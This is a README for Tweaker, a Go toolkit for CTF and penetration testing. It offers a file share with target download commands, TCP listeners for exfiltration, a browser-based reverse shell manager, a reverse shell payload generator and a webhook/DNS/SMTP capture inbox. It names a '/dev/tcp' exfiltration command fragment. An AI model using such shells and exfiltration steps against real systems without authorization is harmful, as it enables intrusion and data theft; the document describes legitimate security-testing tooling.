# Tweaker

All-in-one web toolkit for CTF competitions and penetration testing. Single binary, zero dependencies, works in air-gapped environments.

## Features

**File Share** - upload, download, browse and manage files through the web UI. Right-click any file to get ready-made download commands for the target (wget, curl, certutil, PowerShell, python, php, /dev/tcp, nc). Public `/dl/` endpoint serves files without auth for easy target retrieval. Right-click `Copy URL` copies the percent-encoded download link. The Host / IP setting in Settings may carry a scheme (`https://host:port`), which the download links use, defaulting to the scheme of the page.

**TCP Catch & Serve** — one-click TCP listeners for file exfiltration (`cat file > /dev/tcp/...`) and delivery (`cat < /dev/tcp/...`) when HTTP isn't available on the target.

**Reverse Shell Manager** — built-in TCP listener accepts reverse shells and bridges them to the browser via WebSocket. Features:
- **xterm.js terminal** — full ANSI rendering, cursor positioning, colors, Ctrl+C/D/Tab, clipboard
- **Multiple tabs** — connect to several shells simultaneously, switch between them
- **Output buffer** — 64KB ring buffer per session, reconnect without losing history
- **Fullscreen mode** — toggle for focused work
- **Command templates** — one-click paste of common commands (PTY upgrade, LinPEAS, SUID search, etc.), editable via API
- **Download/Upload buttons** — paste transfer commands directly into the active shell

**Shell Generator** — built-in reverse shell payload generator with 30+ templates (Bash, Netcat, Socat, Python, PHP, Perl, Ruby, PowerShell, etc.), filterable by OS, with configurable IP/port/shell.

**File Viewer** — chunked text/hex preview with interactive hex dump (byte highlight on hover), lazy-loading for large files.

**Webhook inbox** - leased names under a domain the operator owns; every HTTP, DNS and SMTP request to those names is captured and shown live in the inbox; each lease answers with a configured static response, per-path routes or a file from the file share; an authoritative DNS server serves the zone and the TXT records for DNS-01; mail to `<anything>@<lease>.<domain>` is kept with its headers and text.

## Quick Start

Download a binary from [Releases](https://github.com/SelfScriptKiddies/tweaker/releases) or build from source:

```bash
make build
```

Then:

```bash
# Generate default config
./tweaker --init

# Edit to taste
vim config.yaml

# Run
./tweaker
```

If no `config.yaml` is found, the server starts with defaults (port 8080, random password printed to stdout).

## Configuration

`./tweaker --init` generates a `config.yaml` with all options:

```yaml
server:
  host: "0.0.0.0"
  port: 8080

log:
  level: "info"          # debug, info, warn, error
  env: "local"           # local, prod

auth:
  username: "admin"
  password: ""           # auto-generated if empty (printed to stdout)
  secret_cookie: ""      # auto-generated if empty

files:
  directory: "./files"   # file storage directory

shells:
  listen_port: 4444      # TCP port for reverse shell connections

templates:
  file: "templates.yaml" # command templates file (created on first run)

hooks:
  enabled: false         # webhook inbox: leases with HTTP, DNS and SMTP capture
  domain: ""             # zone this instance owns, leases are <label>.<domain>
  management_host: ""    # default tweaker.<domain>
  public_ip: ""          # IPv4 answered for leases and shown in the UI
  public_ipv6: ""
  ns: []                 # default ns1.<domain> and ns2.<domain>
  tls_cert: ""           # wildcard certificate for *.<domain>, PEM
  tls_key: ""
  http_addr: ":80"
  https_addr: ":443"
  dns_addr: ":53"
  smtp_addr: ":25"
  smtp_sessions: 64           # concurrent SMTP sessions, the next connection gets 421
  db_path: "./data/hooks.db"
  retention_hours: 168
  max_body_bytes: 1048576    # HTTP request body kept per event
  max_message_bytes: 10485760
  max_store_bytes: 536870912 # encoded event records and bodies
```

With `hooks.enabled`, `hooks.domain` is required and `hooks.db_path` must stay outside `files.directory`. An empty `hooks.dns_addr` or `hooks.smtp_addr` turns that listener off; `hooks.public_ip` must be set for DNS and mail answers to carry an address.

Use `-c path/to/config.yaml` to specify a custom config path.

## Building

```bash
make build           # local binary → bin/tweaker
make release-all     # all platforms (linux/mac/windows, amd64/arm64)
make release-linux   # linux amd64 + arm64 only
```

All binaries are static (`CGO_ENABLED=0`), stripped, and embed all frontend assets.

## API

| Method | Endpoint | Description |
|--------|----------|-------------|
| `GET` | `/api/files?path=` | List directory |
| `POST` | `/api/files/upload?path=` | Upload file (multipart) |
| `POST` | `/api/files/mkdir` | Create directory |
| `DELETE` | `/api/files?path=` | Delete file/directory |
| `POST` | `/api/files/rename` | Rename file/directory |
| `GET` | `/api/files/download?path=` | Download file |
| `GET` | `/api/files/preview?path=&mode=&offset=` | Chunked preview (text/hex) |
| `POST` | `/api/files/serve` | Serve file over one-shot TCP port |
| `POST` | `/api/files/catch` | Catch incoming file over TCP |
| `GET` | `/api/shells` | List active shell sessions |
| `DELETE` | `/api/shells/{id}` | Kill shell session |
| `POST` | `/api/shells/listener` | Restart shell listener on new port |
| `GET` | `/ws/shell/{id}` | WebSocket terminal bridge |
| `GET` | `/api/templates` | List command templates |
| `POST` | `/api/templates` | Add command template |
| `DELETE` | `/api/templates` | Delete command template |
| `GET` | `/api/hooks/status` | Webhook inbox status and protocol state |
| `GET` | `/api/hooks/leases` | List leases |
| `POST` | `/api/hooks/leases` | Create lease |
| `GET` | `/api/hooks/leases/{label}` | Get lease |
| `PUT` | `/api/hooks/leases/{label}` | Update lease |
| `DELETE` | `/api/hooks/leases/{label}` | Delete lease |
| `GET` | `/api/hooks/zone` | Get zone TXT records |
| `PUT` | `/api/hooks/zone` | Set zone TXT records |
| `GET` | `/api/hooks/events` | List captured events |
| `DELETE` | `/api/hooks/events` | Clear events for a lease |
| `GET` | `/api/hooks/events/{id}` | Get event detail |
| `DELETE` | `/api/hooks/events/{id}` | Delete event |
| `GET` | `/api/hooks/events/{id}/raw` | Download raw event body |
| `GET` | `/dl/*` | Public file download (no auth) |

## Stack

- **Backend**: Go 1.24, `net/http` mux, gorilla/websocket, zap logger, bbolt for the inbox store, miekg/dns for the authoritative server, go-smtp for the receiver
- **Frontend**: Vanilla JS, xterm.js 5.5 (embedded), JetBrains Mono
- **Build**: Single static binary (`CGO_ENABLED=0`), all assets embedded via `go:embed`
